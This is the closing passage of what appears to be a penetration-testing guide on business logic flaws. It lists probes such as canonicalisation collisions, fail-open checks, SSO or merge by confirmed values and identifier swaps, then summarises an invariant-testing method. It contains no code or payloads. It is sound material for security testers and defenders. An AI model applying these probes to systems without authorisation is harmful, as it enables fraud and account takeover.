6. Explore end-of-period edges: month end, trial end, daylight saving, grace windows.
7. Reverse every workflow; the forward path is tested, the undo path is not.
8. Test currencies with different minor units: zero-decimal, three-decimal, eight-decimal.
9. Recover the canonicalisation function and test collisions; concatenation without a delimiter
   is never injective.
10. After a fix, re-enumerate mutation primitives and rerun the attack with each.
11. For every confirm-arbitrary-value primitive, check merge or SSO by that value.
12. Audit checks by failure mode: if a check fails, does the request still process?
13. For composite identifiers, test inverse ordering and field swap.

## Summary

Business logic security is the enforcement of domain invariants under adversarial sequencing,
timing and inputs. If any step trusts the client or a prior step, expect abuse. Identify the value
that moves, state the invariant in one falsifiable sentence, run the cheapest probe with a control,
read the delta from a second endpoint, then chain it to the boundary it crosses. The machine and the
invariant method belong to the neighbors cited above; the class catalog, probes and evidence bar
belong here.
